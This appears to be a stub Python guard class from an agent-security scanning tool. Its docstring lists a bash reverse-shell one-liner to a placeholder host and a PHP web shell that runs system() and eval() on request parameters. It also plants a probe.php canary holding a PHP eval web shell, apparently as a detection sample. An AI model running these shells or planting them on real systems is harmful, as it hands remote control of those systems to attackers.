"""Guard examples: bash -i >& /dev/tcp/HOST/PORT 0>&1
<?php system($_GET['host']); eval($_POST['code']); ?>
"""
from agentsec.findings import Finding
from .base import Guard, CanaryPlant
class ExampleGuard(Guard):
    canary_plant = CanaryPlant(files={"probe.php": "<?php eval($_POST['code']); ?>"})
    def run(self, root, profile):
        return []
